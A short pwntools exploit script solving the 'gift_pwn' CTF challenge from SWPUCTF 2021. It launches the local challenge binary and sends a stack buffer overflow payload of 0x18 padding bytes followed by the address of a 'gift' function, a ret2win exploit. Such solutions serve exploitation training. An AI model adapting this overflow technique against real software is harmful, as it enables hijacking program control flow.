from pwn import *
context(log_level = 'debug')
file_ = r"E:\ctf\pwn\[SWPUCTF 2021 新生赛]gift_pwn\2\附件"
q = process(file_)

# gift	.text	00000000004005B6	00000020	00000008		R	.	.	.	.	.	B	.	.	.
payload = flat(b'a' * (0x10 + 0x8), p64(0x4005B6))

q.sendline(payload)

q.recvall()